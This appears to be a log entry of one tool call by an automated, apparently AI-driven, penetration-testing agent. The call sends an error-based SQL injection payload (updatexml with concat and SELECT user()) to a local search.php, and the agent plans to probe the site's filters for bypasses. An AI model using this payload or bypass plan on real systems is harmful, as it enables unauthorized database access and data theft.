# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试updatexml报错注入，同时观察过滤机制

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect XPATH error or filtered response","directly_call_identifier":"sqli_error_updatexml_search","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=' AND updatexml(1,concat(0x7e,(SELECT user()),0x7e),1)-- ","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"human_readable_thought":"尝试updatexml报错注入，同时观察过滤机制","next_movements":[{"content":"探测search.php输入过滤规则，确认哪些关键词/字符被拦截并寻找绕过方式","id":"test_waf_filter_rules","op":"add"}]}
```

